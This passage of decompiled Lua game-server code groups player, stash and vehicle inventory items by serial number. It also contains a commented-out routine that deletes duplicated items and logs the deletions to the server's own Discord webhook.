end

L1_1(L2_1, L3_1)
L1_1 = {}
function L2_1(A0_2, A1_2)
  local L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2, L19_2, L20_2, L21_2
  L2_2 = ipairs
  L3_2 = A0_2
  L2_2, L3_2, L4_2, L5_2 = L2_2(L3_2)
  for L6_2, L7_2 in L2_2, L3_2, L4_2, L5_2 do
    L8_2 = json
    L8_2 = L8_2.decode
    L9_2 = L7_2.inventory
    if not L9_2 then
      L9_2 = "{}"
    end
    L8_2 = L8_2(L9_2)
    L9_2 = pairs
    L10_2 = L8_2
    L9_2, L10_2, L11_2, L12_2 = L9_2(L10_2)
    for L13_2, L14_2 in L9_2, L10_2, L11_2, L12_2 do
      L15_2 = L14_2.info
      if L15_2 then
        L15_2 = L14_2.info
        L15_2 = L15_2.series
        if L15_2 then
          L15_2 = L14_2.info
          L15_2 = L15_2.series
          L16_2 = L1_1
          L17_2 = L1_1
          L17_2 = L17_2[L15_2]
          if not L17_2 then
            L17_2 = {}
            L18_2 = L14_2.name
            L17_2.name = L18_2
            L17_2.count = 0
            L18_2 = {}
            L17_2.sources = L18_2
          end
          L16_2[L15_2] = L17_2
          L16_2 = L7_2.identifier
          if not L16_2 then
            L16_2 = L7_2.stashname
            if not L16_2 then
              L16_2 = L7_2.plate
            end
          end
          L17_2 = string
          L17_2 = L17_2.format
          L18_2 = "%s:%s"
          L19_2 = A1_2
          L20_2 = L16_2
          L17_2 = L17_2(L18_2, L19_2, L20_2)
          L18_2 = L1_1
          L18_2 = L18_2[L15_2]
          L19_2 = L1_1
          L19_2 = L19_2[L15_2]
          L19_2 = L19_2.count
          L19_2 = L19_2 + 1
          L18_2.count = L19_2
          L18_2 = table
          L18_2 = L18_2.insert
          L19_2 = L1_1
          L19_2 = L19_2[L15_2]
          L19_2 = L19_2.sources
          L20_2 = {}
          L20_2.source = L17_2
          L21_2 = L13_2 or L21_2
          if not L13_2 then
            L21_2 = L14_2.slot
          end
          L20_2.slot = L21_2
          L21_2 = L14_2.info
          L21_2 = L21_2.series
          L20_2.serial = L21_2
          L18_2(L19_2, L20_2)
        end
      end
    end
  end
end

processInventoryData = L2_1

-- function L2_1()
--   local L0_2, L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2, L19_2, L20_2, L21_2, L22_2, L23_2, L24_2, L25_2, L26_2, L27_2, L28_2, L29_2, L30_2, L31_2
--   L0_2 = false
--   L1_2 = ipairs
--   L2_2 = GetPlayers
--   L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2, L19_2, L20_2, L21_2, L22_2, L23_2, L24_2, L25_2, L26_2, L27_2, L28_2, L29_2, L30_2, L31_2 =
--       L2_2()
--   L1_2, L2_2, L3_2, L4_2 = L1_2(L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2,
--     L16_2, L17_2, L18_2, L19_2, L20_2, L21_2, L22_2, L23_2, L24_2, L25_2, L26_2, L27_2, L28_2, L29_2, L30_2, L31_2)
--   for L5_2, L6_2 in L1_2, L2_2, L3_2, L4_2 do
--     L0_2 = true
--   end
--   if L0_2 then
--     L1_2 = print
--     L2_2 = "^2 Duplicate check failed because there is a player on the server ^0"
--     L1_2(L2_2)
--     return
--   end
--   L1_2 = DiscordWebhook
--   L1_2 = L1_2.duplicateitems
--   L2_2 = ExecuteSql
--   L3_2 = "SELECT identifier, inventory FROM `users`"
--   L2_2 = L2_2(L3_2)
--   L3_2 = ExecuteSql
--   L4_2 = "SELECT stashname, inventory FROM `codem_new_stash`"
--   L3_2 = L3_2(L4_2)
--   L4_2 = ExecuteSql
--   L5_2 = "SELECT plate, trunk, glovebox FROM `codem_new_vehicleandglovebox`"
--   L4_2 = L4_2(L5_2)
--   L5_2 = processInventoryData
--   L6_2 = L2_2
--   L7_2 = "Player"
--   L5_2(L6_2, L7_2)
--   L5_2 = processInventoryData
--   L6_2 = L3_2
--   L7_2 = "Stash"
--   L5_2(L6_2, L7_2)
--   L5_2 = ipairs
--   L6_2 = L4_2
--   L5_2, L6_2, L7_2, L8_2 = L5_2(L6_2)
--   for L9_2, L10_2 in L5_2, L6_2, L7_2, L8_2 do
--     L11_2 = json
--     L11_2 = L11_2.decode
--     L12_2 = L10_2.trunk
--     if not L12_2 then
--       L12_2 = "{}"
--     end
--     L11_2 = L11_2(L12_2)
--     L12_2 = json
--     L12_2 = L12_2.decode
--     L13_2 = L10_2.glovebox
--     if not L13_2 then
--       L13_2 = "{}"
--     end
--     L12_2 = L12_2(L13_2)
--     L13_2 = processInventoryData
--     L14_2 = {}
--     L15_2 = {}
--     L16_2 = L10_2.plate
--     L15_2.plate = L16_2
--     L16_2 = json
--     L16_2 = L16_2.encode
--     L17_2 = L11_2
--     L16_2 = L16_2(L17_2)
--     L15_2.inventory = L16_2
--     L14_2[1] = L15_2
--     L15_2 = "Trunk"
--     L13_2(L14_2, L15_2)
--     L13_2 = processInventoryData
--     L14_2 = {}
--     L15_2 = {}
--     L16_2 = L10_2.plate
--     L15_2.plate = L16_2
--     L16_2 = json
--     L16_2 = L16_2.encode
--     L17_2 = L12_2
--     L16_2 = L16_2(L17_2)
--     L15_2.inventory = L16_2
--     L14_2[1] = L15_2
--     L15_2 = "Glovebox"
--     L13_2(L14_2, L15_2)
--   end
--   L5_2 = {}
--   L6_2 = pairs
--   L7_2 = L1_1
--   L6_2, L7_2, L8_2, L9_2 = L6_2(L7_2)
--   for L10_2, L11_2 in L6_2, L7_2, L8_2, L9_2 do
--     L12_2 = L11_2.count
--     if L12_2 > 1 then
--       L12_2 = ipairs
--       L13_2 = L11_2.sources
--       L12_2, L13_2, L14_2, L15_2 = L12_2(L13_2)
--       for L16_2, L17_2 in L12_2, L13_2, L14_2, L15_2 do
--         L18_2 = {}
--         L19_2 = L17_2.source
--         L20_2 = L19_2
--         L19_2 = L19_2.gmatch
--         L21_2 = "[^:]+"
--         L19_2, L20_2, L21_2, L22_2 = L19_2(L20_2, L21_2)
--         for L23_2 in L19_2, L20_2, L21_2, L22_2 do
--           L24_2 = table
--           L24_2 = L24_2.insert
--           L25_2 = L18_2
--           L26_2 = L23_2
--           L24_2(L25_2, L26_2)
--         end
--         L19_2 = L18_2[2]
--         L20_2 = nil
--         L21_2 = string
--         L21_2 = L21_2.find
--         L22_2 = L17_2.source
--         L23_2 = "Trunk"
--         L21_2 = L21_2(L22_2, L23_2)
--         if L21_2 then
--           L20_2 = "Trunk"
--         else
--           L21_2 = string
--           L21_2 = L21_2.find
--           L22_2 = L17_2.source
--           L23_2 = "Glovebox"
--           L21_2 = L21_2(L22_2, L23_2)
--           if L21_2 then
--             L20_2 = "Glovebox"
--           else
--             L21_2 = string
--             L21_2 = L21_2.find
--             L22_2 = L17_2.source
--             L23_2 = "Stash"
--             L21_2 = L21_2(L22_2, L23_2)
--             if L21_2 then
--               L20_2 = "Stash"
--             else
--               L21_2 = string
--               L21_2 = L21_2.find
--               L22_2 = L17_2.source
--               L23_2 = "Player"
--               L21_2 = L21_2(L22_2, L23_2)
--               if L21_2 then
--                 L20_2 = "Player"
--               end
--             end
--           end
--         end
--         if "Trunk" == L20_2 then
--           L21_2 = VehicleInventory
--           L21_2 = L21_2[L19_2]
--           if L21_2 then
--             L21_2 = VehicleInventory
--             L21_2 = L21_2[L19_2]
--             L21_2 = L21_2.trunk
--             L22_2 = L17_2.slot
--             L21_2 = L21_2[L22_2]
--             if L21_2 then
--               L21_2 = VehicleInventory
--               L21_2 = L21_2[L19_2]
--               L21_2 = L21_2.trunk
--               L22_2 = L17_2.slot
--               L21_2[L22_2] = nil
--               L21_2 = UpdateVehicleInventory
--               L22_2 = L19_2
--               L23_2 = VehicleInventory
--               L23_2 = L23_2[L19_2]
--               L23_2 = L23_2.trunk
--               L21_2(L22_2, L23_2)
--               L21_2 = print
--               L22_2 = "^2 DELETE DUPLICATED ITEM FROM TRUNK INVENTORY ^0"
--               L21_2(L22_2)
--             end
--           end
--         else
--           if "Glovebox" == L20_2 then
--             L21_2 = GloveBoxInventory
--             L21_2 = L21_2[L19_2]
--             if L21_2 then
--               L21_2 = GloveBoxInventory
--               L21_2 = L21_2[L19_2]
--               L21_2 = L21_2.glovebox
--               L22_2 = L17_2.slot
--               L21_2 = L21_2[L22_2]
--               if L21_2 then
--                 L21_2 = GloveBoxInventory
--                 L21_2 = L21_2[L19_2]
--                 L21_2 = L21_2.glovebox
--                 L22_2 = L17_2.slot
--                 L21_2[L22_2] = nil
--                 L21_2 = UpdateVehicleGlovebox
--                 L22_2 = L19_2
--                 L23_2 = GloveBoxInventory
--                 L23_2 = L23_2[L19_2]
--                 L23_2 = L23_2.glovebox
--                 L21_2(L22_2, L23_2)
--                 L21_2 = print
--                 L22_2 = "^2 DELETE DUPLICATED ITEM FROM GLOVEBOX INVENTORY ^0"
--                 L21_2(L22_2)
--               end
--             end
--           elseif "Stash" == L20_2 then
--             L21_2 = ExecuteSql
--             L22_2 = "SELECT inventory FROM `codem_new_stash` WHERE stashname = @stashname"
--             L23_2 = {}
--             L23_2["@stashname"] = L19_2
--             L21_2 = L21_2(L22_2, L23_2)
--             L22_2 = nil
--             L23_2 = #L21_2
--             if L23_2 > 0 then
--               L23_2 = json
--               L23_2 = L23_2.decode
--               L24_2 = L21_2[1]
--               L24_2 = L24_2.inventory
--               if not L24_2 then
--                 L24_2 = "{}"
--               end
--               L23_2 = L23_2(L24_2)
--               L22_2 = L23_2
--             else
--               L23_2 = {}
--               L22_2 = L23_2
--             end
--             L23_2 = tostring
--             L24_2 = L17_2.slot
--             L23_2 = L23_2(L24_2)
--             L23_2 = L22_2[L23_2]
--             if L23_2 then
--               L23_2 = tostring
--               L24_2 = L17_2.slot
--               L23_2 = L23_2(L24_2)
--               L22_2[L23_2] = nil
--               L23_2 = ExecuteSql
--               L24_2 = "UPDATE codem_new_stash SET inventory = @inventory WHERE stashname = @stashname"
--               L25_2 = {}
--               L25_2["@stashname"] = L19_2
--               L26_2 = json
--               L26_2 = L26_2.encode
--               L27_2 = L22_2
--               L26_2 = L26_2(L27_2)
--               L25_2["@inventory"] = L26_2
--               L23_2(L24_2, L25_2)
--             end
--             L23_2 = print
--             L24_2 = "^2 DELETE DUPLICATED ITEM FROM STASH INVENTORY ^0"
--             L23_2(L24_2)
--           elseif "Player" == L20_2 then
--             L21_2 = ExecuteSql
--             L22_2 = "SELECT inventory FROM `users` WHERE identifier = @identifier"
--             L23_2 = {}
--             L23_2["@identifier"] = L19_2
--             L21_2 = L21_2(L22_2, L23_2)
--             L22_2 = nil
--             L23_2 = #L21_2
--             if L23_2 > 0 then
--               L23_2 = json
--               L23_2 = L23_2.decode
--               L24_2 = L21_2[1]
--               L24_2 = L24_2.inventory
--               if not L24_2 then
--                 L24_2 = "{}"
--               end
--               L23_2 = L23_2(L24_2)
--               L22_2 = L23_2
--             else
--               L23_2 = {}
--               L22_2 = L23_2
--             end
--             L23_2 = tostring
--             L24_2 = L17_2.slot
--             L23_2 = L23_2(L24_2)
--             L23_2 = L22_2[L23_2]
--             if L23_2 then
--               L23_2 = tostring
--               L24_2 = L17_2.slot
--               L23_2 = L23_2(L24_2)
--               L22_2[L23_2] = nil
--               L23_2 = ExecuteSql
--               L24_2 = "UPDATE users SET inventory = @inventory WHERE identifier = @identifier"
--               L25_2 = {}
--               L25_2["@identifier"] = L19_2
--               L26_2 = json
--               L26_2 = L26_2.encode
--               L27_2 = L22_2
--               L26_2 = L26_2(L27_2)
--               L25_2["@inventory"] = L26_2
--               L23_2(L24_2, L25_2)
--             end
--             L23_2 = print
--             L24_2 = "^2 DELETE DUPLICATED ITEM FROM PLAYER INVENTORY ^0"
--             L23_2(L24_2)
--             goto lbl_309
--             goto lbl_337
--             ::lbl_309::
--             L21_2 = L11_2.name
--             L22_2 = L17_2.serial
--             if not L22_2 then
--               L22_2 = "unkown"
--             end
--             L23_2 = L17_2.slot
--             L24_2 = table
--             L24_2 = L24_2.insert
--             L25_2 = L5_2
--             L26_2 = {}
--             L27_2 = string
--             L27_2 = L27_2.format
--             L28_2 = "**%s** (in %s)"
--             L29_2 = L21_2
--             L30_2 = L20_2
--             L27_2 = L27_2(L28_2, L29_2, L30_2)
--             L26_2.name = L27_2
--             L27_2 = string
--             L27_2 = L27_2.format
--             L28_2 = [[
-- Serial: `%s`
--  Name: `%s`
-- Slot: `%s`]]
--             L29_2 = L22_2
--             L30_2 = L19_2
--             L31_2 = L23_2
--             L27_2 = L27_2(L28_2, L29_2, L30_2, L31_2)
--             L26_2.value = L27_2
--             L26_2.inline = true
--             L24_2(L25_2, L26_2)
--           end
--         end
--         ::lbl_337::
--       end
--     end
--   end
--   function L6_2(A0_3, A1_3)
--     local L2_3, L3_3, L4_3, L5_3, L6_3, L7_3, L8_3, L9_3, L10_3, L11_3, L12_3, L13_3, L14_3
--     L2_3 = {}
--     L3_3 = 1
--     L4_3 = #A0_3
--     L5_3 = A1_3
--     for L6_3 = L3_3, L4_3, L5_3 do
--       L7_3 = {}
--       L8_3 = L6_3
--       L9_3 = math
--       L9_3 = L9_3.min
--       L10_3 = L6_3 + A1_3
--       L10_3 = L10_3 - 1
--       L11_3 = #A0_3
--       L9_3 = L9_3(L10_3, L11_3)
--       L10_3 = 1
--       for L11_3 = L8_3, L9_3, L10_3 do
--         L12_3 = table
--         L12_3 = L12_3.insert
--         L13_3 = L7_3
--         L14_3 = A0_3[L11_3]
--         L12_3(L13_3, L14_3)
--       end
--       L8_3 = table
--       L8_3 = L8_3.insert
--       L9_3 = L2_3
--       L10_3 = L7_3
--       L8_3(L9_3, L10_3)
--     end
--     return L2_3
--   end

--   function L7_2(A0_3)
--     local L1_3, L2_3, L3_3, L4_3, L5_3, L6_3, L7_3, L8_3
--     L1_3 = PerformHttpRequest
--     L2_3 = L1_2
--     function L3_3(A0_4, A1_4, A2_4)
--     end

--     L4_3 = "POST"
--     L5_3 = json
--     L5_3 = L5_3.encode
--     L6_3 = {}
--     L6_3.username = "Inventory Cleaner"
--     L7_3 = {}
--     L8_3 = {}
--     L8_3.title = "Deleted Duplicate Items"
--     L8_3.description = "The following duplicate items have been deleted from vehicle inventories:"
--     L8_3.color = 16711680
--     L8_3.fields = A0_3
--     L7_3[1] = L8_3
--     L6_3.embeds = L7_3
--     L5_3 = L5_3(L6_3)
--     L6_3 = {}
--     L6_3["Content-Type"] = "application/json"
--     L1_3(L2_3, L3_3, L4_3, L5_3, L6_3)
--   end

--   L8_2 = L6_2
--   L9_2 = L5_2
--   L10_2 = 10
--   L8_2 = L8_2(L9_2, L10_2)
--   L9_2 = #L5_2
--   if L9_2 > 0 then
--     L9_2 = ipairs
--     L10_2 = L8_2
--     L9_2, L10_2, L11_2, L12_2 = L9_2(L10_2)
--     for L13_2, L14_2 in L9_2, L10_2, L11_2, L12_2 do
--       L15_2 = L7_2
--       L16_2 = L14_2
--       L15_2(L16_2)
--     end
--   end
-- end

-- DuplicateServerItems = L2_1

-- Citizen.CreateThread(function()
--     Citizen.Wait(15000)
--     DuplicateServerItems()
-- end)
